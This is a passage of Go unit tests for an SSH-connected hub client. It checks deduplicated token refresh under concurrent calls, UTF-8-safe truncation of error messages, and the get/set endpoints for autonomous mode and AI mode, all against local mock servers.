		// Non-JSON >256-rune Cyrillic error body to verify UTF-8 rune truncation.
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = io.WriteString(w, strings.Repeat("Ошибка", 80)) // 480 Cyrillic runes, 960 bytes
	}))
	defer hubSrv.Close()

	var tokenExecs atomic.Int32
	sshSrv := startTestSSHServer(t, testSSHServerConfig{
		AllowedPubKeys:   []ssh.PublicKey{pub},
		AllowDirectTCPIP: true,
		ExecHandler: func(cmd string) (string, uint32) {
			if strings.Contains(cmd, "vigil token") {
				tokenExecs.Add(1)
				time.Sleep(25 * time.Millisecond) // widen window so all 20 goroutines collide on refreshMu
				return fmt.Sprintf("Web UI URL: %s\nAccess Token: %s\n", hubSrv.URL, activeToken.Load().(string)), 0
			}
			return "", 1
		},
	})
	khPath := writeKnownHostsForTest(t, sshSrv.Addr, sshSrv.HostKey)

	cli, err := NewClient(context.Background(), RemoteProfile{
		Name:         "sf-hub",
		SSHHost:      sshSrv.Host,
		SSHPort:      sshSrv.Port,
		SSHUser:      "ops",
		IdentityFile: keyPath,
		TokenMode:    TokenModeDynamic,
	}, DialOptions{
		KnownHostsPath:     khPath,
		DisableSSHAgent:    true,
		DisableDefaultKeys: true,
	})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer cli.Close()

	// Rotate Hub token and fire 20 concurrent Overview calls simultaneously!
	activeToken.Store("tok-v2-rotated")
	beforeExecs := tokenExecs.Load()

	const workers = 20
	start := make(chan struct{})
	errCh := make(chan error, workers)
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			<-start
			_, err := cli.Overview(context.Background())
			errCh <- err
		}()
	}
	close(start)
	wg.Wait()
	close(errCh)

	for err := range errCh {
		if err != nil {
			t.Fatalf("concurrent Overview after 401 rotation failed: %v", err)
		}
	}
	if delta := tokenExecs.Load() - beforeExecs; delta != 1 {
		t.Fatalf("expected singleflight/deduplicated 401 refresh to run EXACTLY 1 SSH exec, ran %d", delta)
	}

	// Verify Cyrillic UTF-8 error truncation never produces invalid UTF-8.
	err = cli.Health(context.Background())
	var apiErr *APIError
	if !errors.As(err, &apiErr) {
		t.Fatalf("expected *APIError from 500 endpoint, got %v", err)
	}
	if !utf8.ValidString(apiErr.Message) {
		t.Fatalf("APIError.Message split multi-byte UTF-8 sequence: %q", apiErr.Message)
	}
	if gotRunes := len([]rune(apiErr.Message)); gotRunes != 256 {
		t.Fatalf("expected 256 runes in truncated error message, got %d", gotRunes)
	}
}

func TestV052ClientAutonomyGetAndSet(t *testing.T) {
	cur := false
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/autonomy":
			_ = json.NewEncoder(w).Encode(map[string]any{"autonomous_mode": cur})
		case r.Method == http.MethodPost && r.URL.Path == "/api/autonomy":
			var body map[string]bool
			if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
				t.Fatal(err)
			}
			cur = body["autonomous_mode"]
			_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "autonomous_mode": cur})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	c := &Client{baseURL: srv.URL, httpCli: srv.Client()}
	ctx := context.Background()

	got, err := c.GetAutonomousMode(ctx)
	if err != nil || got {
		t.Fatalf("GetAutonomousMode = (%v, %v), want (false, nil)", got, err)
	}
	setOn, err := c.SetAutonomousMode(ctx, true)
	if err != nil || !setOn {
		t.Fatalf("SetAutonomousMode(true) = (%v, %v), want (true, nil)", setOn, err)
	}
	got2, err := c.GetAutonomousMode(ctx)
	if err != nil || !got2 {
		t.Fatalf("GetAutonomousMode after set = (%v, %v), want (true, nil)", got2, err)
	}
}

func TestV052ClientAIModeGetAndSet(t *testing.T) {
	cur := "balanced"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/ai-mode":
			_ = json.NewEncoder(w).Encode(map[string]any{"ai_mode": cur})
		case r.Method == http.MethodPost && r.URL.Path == "/api/ai-mode":
			var body map[string]string
			if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
				t.Fatal(err)
			}
			cur = body["ai_mode"]
			_ = json.NewEncoder(w).Encode(map[string]any{"ok": true, "ai_mode": cur})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	c := &Client{baseURL: srv.URL, httpCli: srv.Client()}
	ctx := context.Background()

	if got, err := c.GetAIMode(ctx); err != nil || got != "balanced" {
		t.Fatalf("GetAIMode = (%q, %v), want (balanced, nil)", got, err)
	}
	if set, err := c.SetAIMode(ctx, "ECO"); err != nil || set != "eco" {
		t.Fatalf("SetAIMode(ECO) = (%q, %v), want (eco, nil)", set, err)
	}
}
